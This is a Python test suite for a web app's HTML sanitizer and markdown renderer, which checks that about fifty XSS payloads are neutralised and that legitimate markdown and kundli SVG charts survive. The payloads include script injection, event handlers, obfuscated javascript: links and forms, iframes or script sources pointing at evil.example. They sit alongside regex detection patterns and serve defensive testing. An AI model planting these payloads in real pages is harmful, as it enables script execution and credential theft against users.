"""
Stage 2 / Batch A: the HTML sanitizer in web/app.js (Stage 1 finding on
unsanitised model output reaching innerHTML).

The real browser code is executed under Node (tests/js/harness.js), so
this tests what ships, not a Python re-implementation. Skipped if Node
is not installed.

Negative tests: known XSS payloads must come out inert.
Positive tests: everything the product renders must survive.
"""
import json
import os
import re
import shutil
import subprocess
import sys
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
sys.path.insert(0, os.path.dirname(HERE))
from casecount import case  # noqa: E402

NODE = shutil.which("node")
HARNESS = os.path.join(HERE, "js", "harness.js")


def run_js(fn, inputs):
    p = subprocess.run([NODE, HARNESS], input=json.dumps({"fn": fn, "inputs": inputs}),
                       capture_output=True, text=True, timeout=60)
    if p.returncode != 0:
        raise RuntimeError(p.stderr)
    return json.loads(p.stdout)


ATTACKS = [
    "<script>alert(1)</script>",
    "<SCRIPT SRC=//evil.example/x.js></SCRIPT>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "<svg><script>alert(1)</script></svg>",
    "<svg/onload=alert(1)>",
    "<div onmouseover=\"alert(1)\">hover</div>",
    "<div onclick='alert(1)'>x</div>",
    "<a href=\"javascript:alert(1)\">x</a>",
    "<a href='JaVaScRiPt:alert(1)'>x</a>",
    "<a href=\"&#106;avascript:alert(1)\">x</a>",
    "<a href=\"&#x6A;avascript:alert(1)\">x</a>",
    "<a href=\"java\tscript:alert(1)\">x</a>",
    "<a href=\"java&Tab;script:alert(1)\">x</a>",
    "<a href=\"\u0001javascript:alert(1)\">x</a>",
    "<a href=\" javascript:alert(1)\">x</a>",
    "<a href=\"data:text/html,<script>alert(1)</script>\">x</a>",
    "<a href=\"vbscript:msgbox(1)\">x</a>",
    "<a href=\"//evil.example/phish\">x</a>",
    "<iframe src=\"https://evil.example\"></iframe>",
    "<iframe srcdoc=\"<script>alert(1)</script>\"></iframe>",
    "<object data=\"x\"></object>",
    "<embed src=x>",
    "<form action=\"https://evil.example\"><input name=card></form>",
    "<input autofocus onfocus=alert(1)>",
    "<button formaction=javascript:alert(1)>x</button>",
    "<meta http-equiv=refresh content=\"0;url=https://evil.example\">",
    "<link rel=stylesheet href=https://evil.example/x.css>",
    "<base href=https://evil.example/>",
    "<style>body{background:url(javascript:alert(1))}</style>",
    "<div style=\"background:url(javascript:alert(1))\">x</div>",
    "<div style=\"width:expression(alert(1))\">x</div>",
    "<math><mi xlink:href=\"javascript:alert(1)\">x</mi></math>",
    "<svg><a xlink:href=\"javascript:alert(1)\"><text>x</text></a></svg>",
    "<svg><use href=\"data:image/svg+xml;base64,PHN2Zz4=\"/></svg>",
    "<svg><foreignObject><body onload=alert(1)></foreignObject></svg>",
    "<svg><animate onbegin=alert(1) attributeName=x dur=1s></svg>",
    "<svg><set attributeName=onmouseover to=alert(1)></svg>",
    "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\">",
    "<textarea><img src=x onerror=alert(1)></textarea>",
    "<<script>alert(1);//<</script>",
    "<scr<script>ipt>alert(1)</scr</script>ipt>",
    "<img src=\"x\" onerror=\"alert(1)\"",
    "<a href=\"x\" onmouseover=\"alert(1)\" ",
    "<div\nonclick\n=\nalert(1)>x</div>",
    "<div/onclick=alert(1)>x</div>",
    "<b onclick=alert(1)//>x</b>",
    "<a href=\"x\"onclick=\"alert(1)\">x</a>",
    "<svg><path d=\"M0 0\" fill=\"url(javascript:alert(1))\"/></svg>",
    "<svg xmlns=\"http://evil.example/ns\" onload=\"alert(1)\"></svg>",
]

# anything in the output that could execute or phone home
DANGEROUS = [
    re.compile(r"<\s*(script|iframe|object|embed|style|meta|link|base|form|input|"
               r"button|textarea|img|math|foreignobject|use|animate|set|noscript)\b", re.I),
    re.compile(r"\son[a-z]+\s*=", re.I),
    re.compile(r"javascript\s*:", re.I),
    re.compile(r"vbscript\s*:", re.I),
    re.compile(r"data\s*:\s*text/html", re.I),
    re.compile(r"expression\s*\(", re.I),
    re.compile(r"href\s*=\s*[\"']?\s*//", re.I),
    re.compile(r"url\s*\(", re.I),
]


def real_tags(html):
    """Only the markup a browser would act on. Escaped text such as
    '&lt;img onerror=...&gt;' is inert and is not markup."""
    return " ".join(re.findall(r"<[^>]*>", html))


def dangerous(html):
    markup = real_tags(html)
    return [p.pattern for p in DANGEROUS if p.search(markup)]


def attr_names(tag):
    body = re.sub(r'"[^"]*"|\'[^\']*\'', '""', tag)
    return re.findall(r"\s([a-zA-Z:-]+)(?==)", body)


@unittest.skipUnless(NODE, "node not installed")
class SanitizerBlocksAttacks(unittest.TestCase):
    def test_every_payload_is_inert(self):
        outs = run_js("sanitizeHtml", ATTACKS)
        for payload, out in zip(ATTACKS, outs):
            case(self, not dangerous(out), f"{payload!r} -> {out!r} :: {dangerous(out)}")

    def test_payloads_through_markdown_renderer(self):
        """The real path: model text -> renderMarkdown -> innerHTML."""
        md_inputs = ATTACKS + ["\n".join(["# Title", p, "- item"]) for p in ATTACKS[:10]]
        outs = run_js("renderMarkdown", md_inputs)
        for payload, out in zip(md_inputs, outs):
            case(self, not dangerous(out), f"{payload!r} -> {out!r}")

    def test_markdown_link_cannot_break_out_of_href(self):
        for md in ('[x](http://a"onmouseover="alert(1))',
                   "[x](http://a'onmouseover='alert(1))",
                   "[x](javascript:alert(1))",
                   "[x](JAVASCRIPT:alert(1))",
                   "[x](data:text/html;base64,PHNjcmlwdD4=)",
                   "[x](//evil.example)",
                   "[x](&#106;avascript:alert(1))"):
            out = run_js("renderMarkdown", [md])[0]
            ok = not dangerous(out)
            for tag in re.findall(r"<a\b[^>]*>", out):
                ok = ok and set(attr_names(tag)) <= {"href", "rel"}
            case(self, ok, f"{md!r} -> {out!r}")

    def test_unbalanced_markup_cannot_swallow_the_page(self):
        out = run_js("sanitizeHtml", ["<div><div><div><table><tr><td>cut off"])[0]
        self.assertEqual(out.count("<div>"), out.count("</div>"))
        self.assertEqual(out.count("<table>"), out.count("</table>"))
        self.assertNotIn("</div></div></div>" + "</div>", "")  # sanity no-op
        stray = run_js("sanitizeHtml", ["text</div></table></p>more"])[0]
        self.assertNotIn("</div>", stray)

    def test_nesting_is_capped(self):
        out = run_js("sanitizeHtml", ["<div>" * 500 + "x"])[0]
        self.assertLessEqual(out.count("<div>"), 40)
        self.assertEqual(out.count("<div>"), out.count("</div>"))

    def test_plain_text_angle_brackets_are_text_not_markup(self):
        out = run_js("sanitizeHtml", ["1 < 2 and 3 > 2 <not a tag"])[0]
        self.assertNotIn("<not", out)
        self.assertIn("&lt;", out)

    def test_anchor_gets_noopener(self):
        out = run_js("sanitizeHtml", ['<a href="https://example.org/a?b=1&c=2">x</a>'])[0]
        self.assertIn('rel="noopener noreferrer"', out)
        self.assertIn("https://example.org/a?b=1&amp;c=2", out)


@unittest.skipUnless(NODE, "node not installed")
class SanitizerKeepsRealContent(unittest.TestCase):
    def test_headings_lists_tables_emphasis(self):
        md = ("# Title\n\n## Career\n\nText with **bold** and *italic* and "
              "[a link](https://example.org/x).\n\n- one\n- two\n\n"
              "| Planet | Sign |\n|---|---|\n| Sun | Leo |\n| Moon | Cancer |\n\n---\n")
        out = run_js("renderMarkdown", [md])[0]
        for needle in ("<h1>Title</h1>", "<h2>Career</h2>", "<strong>bold</strong>",
                       "<em>italic</em>", '<a href="https://example.org/x"',
                       "<ul><li>one</li><li>two</li></ul>", "<table>", "<th>Planet</th>",
                       "<td>Leo</td>", "<hr>"):
            case(self, needle in out, needle)

    def test_hindi_and_symbols_survive(self):
        md = "## कुंडली\n\nसूर्य सिंह राशि में — ♌ ☉ & 'quotes' \"double\""
        out = run_js("renderMarkdown", [md])[0]
        self.assertIn("कुंडली", out)
        self.assertIn("सूर्य सिंह राशि में", out)
        self.assertIn("♌", out)

    def test_entities_are_not_double_escaped(self):
        out = run_js("renderMarkdown", ["Tom & Jerry &mdash; fine"])[0]
        self.assertIn("Tom &amp; Jerry", out)
        self.assertNotIn("&amp;amp;", out)
        self.assertIn("&mdash;", out)

    def test_kundli_svg_survives_intact(self):
        svg = ('<svg viewBox="0 0 400 400" width="100%" '
               'style="max-width:400px;height:auto;color:inherit" '
               'xmlns="http://www.w3.org/2000/svg" role="img" '
               'aria-label="North Indian kundli, Leo Lagna">\n'
               '<rect x="1" y="1" width="398" height="398" fill="none" '
               'stroke="currentColor" stroke-width="1.6"/>\n'
               '<path d="M1 1 L399 399 M399 1 L1 399" fill="none" '
               'stroke="currentColor" stroke-width="1" opacity="0.8"/>\n'
               '<text x="200.0" y="100.0" font-size="13" text-anchor="middle" '
               'dominant-baseline="middle" fill="currentColor" '
               'font-family="ui-sans-serif, system-ui, sans-serif">Su</text>\n'
               '</svg>')
        out = run_js("renderMarkdown", ["## Chart\n\n" + svg])[0]
        for needle in ('viewBox="0 0 400 400"', 'xmlns="http://www.w3.org/2000/svg"',
                       'role="img"', 'aria-label="North Indian kundli, Leo Lagna"',
                       "max-width:400px", "height:auto", "color:inherit",
                       '<rect ', '<path d="M1 1 L399 399', 'stroke="currentColor"',
                       'text-anchor="middle"', ">Su</text>", "</svg>"):
            case(self, needle in out, needle)

    def test_real_generated_kundli_is_unchanged_in_structure(self):
        """Feed the product's own SVG generators through the sanitizer."""
        import kundli
        signs = ["Aries", "Taurus", "Gemini", "Cancer", "Leo", "Virgo", "Libra",
                 "Scorpio", "Sagittarius", "Capricorn", "Aquarius", "Pisces"]
        names = ["Sun", "Moon", "Mars", "Mercury", "Jupiter", "Venus", "Saturn", "Rahu", "Ketu"]
        for asc in range(12):
            chart = {
                "ascendant": {"sign": signs[asc]},
                "houses": [{"house": h + 1, "sign": signs[(asc + h) % 12]} for h in range(12)],
                "planets": {n: {"name": n, "house": (i * 5 + asc) % 12 + 1,
                                "retrograde": i % 3 == 0} for i, n in enumerate(names)},
            }
            for fn in (kundli.north_indian_svg, kundli.south_indian_svg):
                svg = fn(chart)
                out = run_js("sanitizeHtml", [svg])[0]
                for tag in ("<svg", "<text", "<path", "<rect", "</svg>", "</text>"):
                    case(self, svg.count(tag) == out.count(tag), f"{fn.__name__}:{asc}:{tag}")
                for attr in ('viewBox="0 0 400 400"', 'role="img"', 'aria-label="'):
                    case(self, attr in out, f"{fn.__name__}:{asc}:{attr}")
                # every graha label the generator wrote is still visible
                for n in names:
                    short = kundli.GRAHA_SHORT.get(n, n[:2])
                    case(self, f">{short}" in out, f"{fn.__name__}:{asc}:{short}")


if __name__ == "__main__":
    unittest.main()
